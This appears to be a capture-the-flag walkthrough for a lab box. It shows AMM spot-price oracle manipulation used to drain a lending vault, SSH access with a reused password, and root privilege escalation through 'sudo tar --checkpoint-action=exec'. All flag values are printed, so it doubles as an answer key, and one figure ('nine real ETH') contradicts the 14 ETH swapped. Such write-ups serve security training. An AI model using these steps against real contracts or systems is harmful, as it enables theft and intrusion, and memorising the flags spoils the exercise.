# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -t ctf-boxes/ledgerfall-expert-oraclemanip:latest -f docker/Dockerfile .`,
running it with a test `CTF_SECRET`, and solving each flag against
that live container. No flag below was read off disk as a shortcut --
each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it).
`GET /` on port `8547` gives you `GovToken`, `MiniAMM`, and
`LendingVault`'s addresses, full Solidity source for all three, and
ten pre-funded dev accounts (private keys included) -- use any of
`[1]`-`[9]` as your own wallet. The pool starts seeded with 10 ETH /
500,000 GovToken, and `LendingVault` starts funded with 20 ETH.

## Flags 1 & 2 -- recon + source-read freebies

```
$ curl http://<host>:8547/
== Ledgerfall Labs -- Case 6: LendingVault ==
...
$ curl http://<host>:8547/flags
{"1":"HLC{b9e9e19e2c}","2":"HLC{e3a48800bb}", "3":"locked -- ...", ...}
```

## Flag 3 -- swap to spike the price (and get tokens)

`MiniAMM.getPrice()` is just the raw ratio of its two reserves --
`reserveETH * 1e18 / reserveToken` -- with no TWAP and no protection
against single-transaction manipulation. Swapping ETH for GovToken
does two things at once: it gives you tokens to use as collateral,
*and* it drives the reserve ratio (the "price") up in the same move,
since `swapETHForToken` increases `reserveETH` and decreases
`reserveToken`:

```
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <MiniAMM address> "swapETHForToken()" --value 9000000000000000000
status               1 (success)

$ curl http://<host>:8547/flags
{"3":"HLC{339c66263e}", ...}
```

## Flags 4 & 5 -- borrow against the inflated collateral, drain the vault

`LendingVault.borrow` values your collateral as
`token.balanceOf(you) * amm.getPrice() / 1e18`. One 9-ETH swap wasn't
quite enough to clear the vault's 20-ETH balance (it landed around
17.1 ETH of borrowing power) -- a second swap pushes it comfortably
over:

```
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <MiniAMM address> "swapETHForToken()" --value 5000000000000000000

$ cast call --rpc-url http://<host>:8545 <GovToken address> \
    "balanceOf(address)(uint256)" 0x70997970C51812dc3A010C7d01b50e0d17dc79C8
291668
$ cast call --rpc-url http://<host>:8545 <MiniAMM address> "getPrice()(uint256)"
115200737284718622199182074765278
```

`291668 * 115200737284718622199182074765278 / 1e18` is about 33.6 ETH
of "collateral" against nine real ETH of swaps -- comfortably more
than the vault's real 20 ETH:

```
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <LendingVault address> "borrow(uint256)" 20000000000000000000
status               1 (success)

$ cast balance --rpc-url http://<host>:8545 <LendingVault address>
0

$ curl http://<host>:8547/flags
{"1":"HLC{b9e9e19e2c}","2":"HLC{e3a48800bb}","3":"HLC{339c66263e}",
 "4":"HLC{b9339c0210}","5":"HLC{376b0a5687}"}
```

## Flag 6 -- SSH foothold

```
$ ssh svc_lending@<host> -p 22
(password: Oracle-Spike-8!  -- the deploy account's own password,
 reused here per entrypoint.sh's in-universe lesson about reuse)
$ cat ~/user.txt
HLC{ecf614ce6c}
```

## Flag 7 -- notes.txt

```
$ cat ~/notes.txt
To-do:
- Stop reusing the LendingVault deploy account's password for this
  shell account's own login.
- Ops gave me passwordless sudo on 'tar' ages ago so I could pull log
  archives without bugging IT for root. Never got around to asking for
  anything narrower.

Flag 7: HLC{b659b96d6d}
```

## Flags 8-10 -- GTFOBins privesc via `tar`

`sudo -l` confirms the clue: passwordless `sudo` on `/usr/bin/tar`.
`tar`'s `--checkpoint-action=exec=` is a textbook GTFOBins entry --
it runs an arbitrary command as root mid-archive:

```
$ sudo tar cf /dev/null /dev/null --checkpoint=1 \
    --checkpoint-action=exec="cat /var/log/ledgerfall_ops.log"
[ops] LendingVault flagged for the independent audit after the raw AMM
      spot-price oracle read was spotted in a routine code read
[ops] svc_lending password unchanged since provisioning

Flag 8: HLC{830578a54c}

$ sudo tar cf /dev/null /dev/null --checkpoint=1 \
    --checkpoint-action=exec="cat /root/audit_notes.txt"
This contract was flagged for the independent audit the moment Wren's
engagement started. Nobody got to it before you did.

Flag 9: HLC{1b6ce76dc4}

$ sudo tar cf /dev/null /dev/null --checkpoint=1 \
    --checkpoint-action=exec="cat /root/root.txt"
HLC{041af86d41}
```

All 10 flags obtained, end to end: manipulating `MiniAMM`'s raw spot
price in two swaps and borrowing against the inflated collateral
drains `LendingVault`'s real ETH (flags 1-5), then the SSH foothold
and a `sudo tar` GTFOBins privesc gets you root (flags 6-10).

Note: `GovToken.mint()` has no access control at all, which would let
you mint arbitrary collateral directly without ever touching the
price oracle -- a separate, even more direct bug. This walkthrough
intentionally uses the AMM-manipulation path the box's own story is
about, not that shortcut.
